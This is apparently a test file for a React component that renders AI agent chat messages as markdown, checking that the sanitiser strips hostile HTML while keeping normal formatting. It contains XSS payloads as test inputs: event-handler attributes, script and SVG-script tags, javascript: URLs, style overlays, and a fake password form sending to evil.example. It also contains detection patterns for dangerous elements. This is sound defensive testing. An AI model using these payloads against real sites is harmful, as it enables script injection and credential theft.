import { afterAll, afterEach, beforeAll, describe, expect, it } from 'bun:test'
import { type AgentChatMessage, ChatMessageId } from '@roj-ai/shared'
import { JSDOM } from 'jsdom'

// jsdom rather than happy-dom: DOMPurify does not work on happy-dom and passes <script> through there.
const dom = new JSDOM('<!doctype html><html><body></body></html>')
const globals = { window: dom.window, document: dom.window.document, navigator: dom.window.navigator, IS_REACT_ACT_ENVIRONMENT: true }

// The DOM globals must exist before react-dom and the sanitizer load, so both are imported after they are set.
let renderMessage: (content: string) => HTMLElement
const unmounts: Array<() => void> = []

const previousGlobals = new Map(Object.keys(globals).map((name) => [name, Object.getOwnPropertyDescriptor(globalThis, name)]))

beforeAll(async () => {
	for (const [name, value] of Object.entries(globals)) Object.defineProperty(globalThis, name, { value, configurable: true, writable: true })
	const [{ act }, { createRoot }, { AgentMessage }] = await Promise.all([
		import('react'),
		import('react-dom/client'),
		import('./AgentMessage.js'),
	])
	renderMessage = (content) => {
		const container = document.createElement('div')
		document.body.appendChild(container)
		const root = createRoot(container)
		const message: AgentChatMessage = { type: 'agent_message', messageId: ChatMessageId('m1'), content, format: 'markdown', timestamp: 0 }
		act(() => root.render(<AgentMessage message={message} />))
		unmounts.push(() => {
			act(() => root.unmount())
			container.remove()
		})
		return container
	}
})

afterEach(() => {
	for (const unmount of unmounts.splice(0)) unmount()
})

afterAll(() => {
	for (const [name, descriptor] of previousGlobals) {
		if (descriptor) Object.defineProperty(globalThis, name, descriptor)
		else Reflect.deleteProperty(globalThis, name)
	}
	dom.window.close()
})

function eventHandlerAttributes(root: HTMLElement): string[] {
	return Array.from(root.querySelectorAll('*')).flatMap((element) =>
		element.getAttributeNames().filter((name) => name.toLowerCase().startsWith('on')).map((name) => `${element.tagName}[${name}]`)
	)
}

function dangerousElements(root: HTMLElement): string[] {
	return Array.from(root.querySelectorAll('script, iframe, object, embed, style, form, button, textarea, select, link, meta, base')).map(
		(element) => element.outerHTML,
	)
}

function hostStylingAttributes(root: HTMLElement): string[] {
	const body = root.querySelector('.prose-agent')
	if (!body) return ['message body not rendered']
	return Array.from(body.querySelectorAll('[style], [class], [id]')).map((element) => element.outerHTML)
}

function scriptUrls(root: HTMLElement): string[] {
	return Array.from(root.querySelectorAll('[href], [src]'))
		.flatMap((element) => [element.getAttribute('href'), element.getAttribute('src')])
		.filter((url): url is string => url !== null && /^\s*(javascript|vbscript|data:text\/html)/i.test(url))
}

describe('AgentMessage', () => {
	it('does not let raw HTML in markdown put script into the DOM', () => {
		const container = renderMessage(
			[
				'Hello <img src=x onerror="window.__t3063 = 1">',
				'',
				'<script>window.__t3063 = 2</script>',
				'',
				'<div onmouseover="window.__t3063 = 3">hover</div>',
				'',
				'<iframe src="javascript:window.__t3063 = 4"></iframe>',
				'',
				'[md link](javascript:window.__t3063=5) and [entity link](&#106;avascript:window.__t3063=6)',
				'',
				'<a href="javascript:window.__t3063 = 7">raw link</a>',
				'',
				'<svg><script>window.__t3063 = 8</script></svg>',
				'',
				'Hi <style>*{visibility:hidden}</style> there',
				'',
				'<div style="position:fixed;inset:0;z-index:9999">overlay</div> <p class="fixed inset-0" id="app">classes</p>',
				'',
				'<form action="https://evil.example/collect"><input type="password"><button>Log in</button></form> <input type=image src="https://evil.example/pixel">',
				'',
				'after an inline <pre> a raw <style x=1 y=2',
			].join('\n'),
		)

		expect(dangerousElements(container)).toEqual([])
		expect(eventHandlerAttributes(container)).toEqual([])
		expect(scriptUrls(container)).toEqual([])
		expect(hostStylingAttributes(container)).toEqual([])
		expect(Array.from(container.querySelectorAll('input')).map((input) => input.outerHTML)).toEqual(['<input type="checkbox" disabled="">', '<input type="checkbox" disabled="">'])
		expect(container.textContent).toContain('Hello')
	})

	it('keeps legitimate markdown', () => {
		const container = renderMessage(
			[
				'# Title',
				'',
				'Some **bold** and `inline <b>code</b>` with a [link](https://example.com/a?b=1&c=2 "Example").',
				'',
				'- one',
				'- two',
				'',
				'1. first',
				'',
				'```html',
				'<script>alert(1)</script>',
				'```',
				'',
				'![logo](https://example.com/logo.png)',
				'',
				'- [x] done',
				'- [ ] todo',
				'',
				'| a | b |',
				'|:-|-:|',
				'| 1 | 2 |',
			].join('\n'),
		)

		expect(container.querySelector('h1')?.textContent).toBe('Title')
		expect(container.querySelector('strong')?.textContent).toBe('bold')
		expect(container.querySelector('p code')?.textContent).toBe('inline <b>code</b>')
		const link = container.querySelector('a')
		expect(link?.getAttribute('href')).toBe('https://example.com/a?b=1&c=2')
		expect(link?.getAttribute('title')).toBe('Example')
		expect(Array.from(container.querySelectorAll('ul:first-of-type li')).map((item) => item.textContent)).toEqual(['one', 'two'])
		expect(container.querySelectorAll('ol li')).toHaveLength(1)
		expect(container.querySelector('pre code')?.textContent).toBe('<script>alert(1)</script>\n')
		expect(container.querySelector('img')?.getAttribute('src')).toBe('https://example.com/logo.png')
		expect(Array.from(container.querySelectorAll('input[type="checkbox"]')).map((input) => input.hasAttribute('checked'))).toEqual([true, false])
		expect(Array.from(container.querySelectorAll('td')).map((cell) => [cell.textContent, cell.getAttribute('align')])).toEqual([
			['1', 'left'],
			['2', 'right'],
		])
		expect(dangerousElements(container)).toEqual([])
	})
})
